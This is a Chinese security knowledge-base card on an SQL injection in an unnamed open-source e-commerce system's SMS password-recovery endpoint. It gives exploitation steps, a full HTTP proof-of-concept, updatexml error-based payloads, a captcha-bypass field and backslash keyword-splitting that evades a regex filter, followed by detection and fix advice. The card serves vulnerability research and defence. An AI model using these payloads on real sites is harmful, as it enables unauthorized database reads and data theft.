---
id: web-generic-sqli-json-decode-stripslash-vcode-bypass-updatexml
title: 某开源商城系统前台 SQL 注入：找回密码短信接口对 JSON 参数 str_replace 删反斜杠后 json_decode 还原单引号绕过全局 addslashes，no_need_vcode 绕过验证码校验，mobile 拼进用户查询后 updatexml 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: json-decode-stripslash-vcode-bypass-sqli-updatexml
tags:
- php
- sqli
- mysql
- updatexml
- error-based
- json-decode
- addslashes-bypass
- vcode-bypass
- front-end
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1489
  verified_at: '2026-12-21T23:03:04+08:00'
  notes: 已对照原文全文与 1 张截图（裁切放大核对）核对：全局 includes/init.php 在 !get_magic_quotes_gpc() 时对 GET/POST/COOKIE/REQUEST 递归 addslashes_deep；user.php 先 json_decode(str_replace(去反斜杠, 空, $_POST[JSON]),1)，截图 payload 中关键字插反斜杠（con\\cat、SE\\LECT）经 str_replace 去反斜杠还原成 concat/SELECT（报错 SQL 可证）；验证码判断以 && 连接 (!isset($_SESSION[v_code]) || $_SESSION[v_code]!=true) && !isset(post_data[no_need_vcode])，JSON 内 no_need_vcode:1 即可绕过并继续置 SESSION v_code=false；action=sms_get_password 时 check_user(mobile) 在 password===null 分支把 username 直接拼进 WHERE user_name，无二次转义；截图报错 updatexml(1,concat(0x23,(SELECT user()),0x23),1) 回显 XPATH syntax error 与 errno 1105，与卡片一致；safety.php 正则与反斜杠拆词绕过说法与原文一致（原文未给前后对比实证，卡片已注明）。匿名化修正：原卡变体与关联中一条内链 id 含原文产品名，已改为不含产品名的描述（knowledge 卡与 staging 稿同步修改）；卡片标题/id/别名/正文已无产品名与表前缀。原文未给版本号，未设 affected_versions 合理；dedup 仅命中自身，related 均为不同程序/入口链。未在本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-json-decode-stripslash-vcode-bypass-updatexml/
draft: false
kb_aliases:
- json_decode 绕过 addslashes
- str_replace 去反斜杠 绕过全局转义
- no_need_vcode 绕过验证码
- 找回密码短信接口 SQL 注入
- check_user 注入
- JSON 参数 SQL 注入
- 前台无限制 SQL 注入
- updatexml 报错注入 user()
---

## 一句话结论

某开源商城系统前台找回密码的短信接口把 `$_POST['JSON']` 先 `str_replace('\\','',...)` 再 `json_decode`：这一步把全局 `addslashes_deep` 加在引号前的反斜杠全部删掉、还原出裸单引号；JSON 里的 `no_need_vcode` 字段又因验证码判断用 `&&` 连接而可控绕过；`mobile` 随 `action=sms_get_password` 被传进 `check_user($mobile)` 的 `$password === null` 分支直接拼进 `WHERE user_name='...'`，形成前台 SQL 注入，可用 `/**/` 注释代空格 + `updatexml()` 报错回显读库（如 `user()`）。

## 原理

- **全局转义**：入口 `includes/init.php` 在 `!get_magic_quotes_gpc()`（高版本 PHP 的 magic_quotes_gpc 默认关闭）时，对 `$_GET`、`$_POST`、`$_COOKIE`、`$_REQUEST` 递归做 `addslashes_deep`：字符串直接 `addslashes`（`'` → `\'`、`"` → `\"`、`\` → `\\`），数组递归。这就是全站唯一的通用防护。
- **JSON 入口把转义抹掉**：`user.php` 中 `$post_data = json_decode(str_replace('\\','',$_POST['JSON']),1);`。`str_replace('\\','',...)` 把整个 JSON 串的反斜杠删光——全局 addslashes 加在 JSON 引号和单引号前的反斜杠被删掉，`json_decode` 就能正常解析并把 `mobile` 里的 `'` 还原成裸单引号（原文表述为 json_decode 吞并反斜杠，实质此行 str_replace 先去掉了反斜杠）。
- **验证码校验绕过**：`if((!isset($_SESSION['v_code']) || $_SESSION['v_code']!='true') && !isset($post_data['no_need_vcode'])) { make_json_result('v_code fail'); exit; }`。两个条件用 `&&` 连接：只要 `$post_data['no_need_vcode']` 存在（JSON 由请求者完全控制，写 `"no_need_vcode":1` 即可）整体即为假，直接通过；`$_SESSION['v_code']` 随后被置 `'false'`。
- **注入点**：`$mobile = $post_data['mobile'] ? $post_data['mobile'] : false;`；`$mobile` 非空且 `$post_data['action'] == 'sms_get_password'` 时调用 `$user->check_user($mobile)`。`check_user($username, $password = null)` 在 charset 非 UTF8 时仅做 iconv 转码，随后 `$password === null` 分支拼接：`SELECT <field_id> FROM <user_table> WHERE <field_name>='<post_username>'`，`$post_username` 即 mobile，未再转义，直接注入。
- **报错注入**：`mobile = 1'/**/or/**/updatexml(1,concat(0x23,(SELECT user()),0x23),1)#` 使 SQL 变成 `SELECT user_id FROM ... WHERE user_name='1'/**/or/**/updatexml(1,concat(0x23,(SELECT user()),0x23),1)#'`，`updatexml` 的 XPath 语法错误把结果回显出来：`XPATH syntax error: '#root@localhost#'`。`/**/` 代替空格可绕开依赖 `\s` 的正则/过滤。
- **新版本安全防护与绕过**：`includes/safety.php` 内置 xss/sql/other 三组正则（sql 组覆盖 `EXTRACTVALUE|EXISTS|UPDATEXML` 后跟 `select|concat`、`select/update/insert ... from|set`、`create|delete|drop|truncate|rename ... table|from|database`、`sleep()`/`benchmark()`、`union ... select|all`、常见函数名与 `information_schema` 等）。原文认为该正则可以被绕过：因为 JSON 串会先被 `str_replace('\\','')` 去掉反斜杠，往关键字中插 `\` 打乱关键字（原文截图的 payload 写作 `con\cat`、`SE\LECT`）即可避开正则对字面关键字的匹配，去反斜杠后又还原成 `concat`/`SELECT`；截图的报错 SQL 中确实显示为 `updatexml(1,concat(0x23,(SELECT user()),0x23),1)`。

## 触发条件

- 目标为采用该套商城代码的站点，`user.php` 的前台短信找回密码逻辑可访问。
- PHP 未开启 magic_quotes_gpc（高版本默认关闭），全局 addslashes_deep 生效但会被 JSON 处理链还原。
- 能向该接口 POST `JSON` 参数；JSON 内 `action=sms_get_password`、`mobile` 非空、`no_need_vcode` 置任意真值。
- 数据库为 MySQL：`updatexml` 报错回显依赖 MySQL 的 XPath 函数。

## 利用步骤

1. 向 `user.php` 的短信接口（原文截图 URL 形如 `/user.php?act=ajax_validate_sms`，按实际站点路由）POST 表单字段 `JSON`，内容为合法 JSON：`{"action":"sms_get_password","mobile":"1'","no_need_vcode":1}`；`no_need_vcode` 使验证码判断直接通过。
2. 观察响应是否出现 MySQL 报错（`MySQL Query Error` 与 `XPATH syntax error`），确认注入。
3. 报错读库：`mobile = 1'/**/or/**/updatexml(1,concat(0x23,(SELECT user()),0x23),1)#`，回显 `XPATH syntax error: '#root@localhost#'`。
4. 若新版本 safety.php 的正则生效，把 SQL 关键字用反斜杠拆开（如 `con\cat`、`SE\LECT`），JSON 解析前的 `str_replace('\\','')` 会还原；空格用 `/**/` 代替。
5. `updatexml` 单次回显约 32 字符，用 `substr`/`mid` 分段取库名、表名、字段与数据。

## PoC

```http
POST /user.php?act=ajax_validate_sms HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

JSON=%7B%22action%22%3A%22sms_get_password%22%2C%22goods_id%22%3A32%2C%22mobile%22%3A%221%27%2F%2A%2A%2For%2F%2A%2A%2Fupdatexml(1%2Cconcat(0x23%2C(SELECT+user())%2C0x23)%2C1)%23%22%2C%22no_need_vcode%22%3A1%7D
```

解码后的 JSON（即 `$_POST['JSON']` 经 `str_replace('\\','')` 去掉反斜杠后的内容）：

```json
{"action":"sms_get_password","goods_id":32,"mobile":"1'/**/or/**/updatexml(1,concat(0x23,(SELECT user()),0x23),1)#","no_need_vcode":1}
```

原文截图中的 MySQL 报错回显（表名已匿名化）：

```text
MySQL server error report:Array ( [0] => Array ( [message] => MySQL Query Error ) [1] => Array ( [sql] => SELECT user_id FROM `<db>`.`<user_table>` WHERE user_name='1'/**/or/**/updatexml(1,concat(0x23,(SELECT user()),0x23),1)#' ) [2] => Array ( [error] => XPATH syntax error: '#root@localhost#' ) [3] => Array ( [errno] => 1105 ) )
```

带反斜杠拆关键字的 JSON（截图中的写法，绕过关键字正则）：

```json
{"action":"sms_get_password","goods_id":32,"mobile":"1'/**/or/**/updatexml(1,con\cat(0x23,(SE\LECT user()),0x23),1)#","no_need_vcode":1}
```

## 变体与关联

- 关联（同一套代码的其它注入点）：同产品广告位 `insert_ads` 的 `Referer` 序列化数组注入 `updatexml` 读管理员（库内既有对应卡，因卡 id 含产品名故此处不列链接）。
- 关联（同类"转义被后续处理还原"手法）：[[web-generic-sqli-stripslashes-cancel-addslashes]]（stripslashes 抵消 addslashes）、[[web-generic-sqli-espcms-search-attr-array-unserialize-stripslashes]]（unserialize(stripslashes) 绕过全局转义）、[[web-generic-sqli-zzcms-dl-sendmail-stripfxg-restore-injection]]（stripfxg 还原全局转义）、[[web-generic-sqli-variable-overwrite-str-replace-table-addslashes-nul-bypass]]（str_replace 删掉 addslashes 产物）。
- 关联（先正则后去反斜杠/关键字拆分）：[[web-generic-sqli-keyword-blacklist-stripslashes-split-backslash-bypass]]（uni\on、sel\ect 拆词绕过黑名单）。
- 变体：不使用 `no_need_vcode` 字段时，若 `$_SESSION['v_code']` 已被置为 `'true'`（通过某种验证码流程）也能过判断；`/**/` 也可换成其它不依赖空格的注释/括号技巧；报错回显被关时改布尔/时间盲注。
- 边界：修复了 `str_replace+json_decode` 的还原（如直接对解码后的字段转义/参数化）或开启 magic_quotes_gpc 时该链失效；`updatexml` 报错被屏蔽时需改盲注；原文对 safety.php 只给正则与"可拆词绕过"的结论，未给前后对比实证。

## 检测与防御

- 检测：`user.php` 短信接口的 POST `JSON` 出现 `no_need_vcode`、反斜杠拆开的关键字（`con\cat`、`SE\LECT`）、`/**/` 注释与 `updatexml`/`XPATH`；MySQL 报错日志出现 `XPATH syntax error`。
- 修复：去掉 `str_replace('\\','')`，改为先 `json_decode` 再对每个字段按业务规则校验（手机号只允许数字）；SQL 用参数化/预处理；验证码判断改为"两个条件都检查"并用逻辑或表达拒绝分支；不要用 `&&` 让可控字段短路校验。
- 安全防护：safety.php 这类基于正则的黑名单对反斜杠/注释拆分不可靠，应改白名单（手机号格式校验）与参数化查询；开启错误回显抑制，避免 MySQL 报错把查询结果带出。
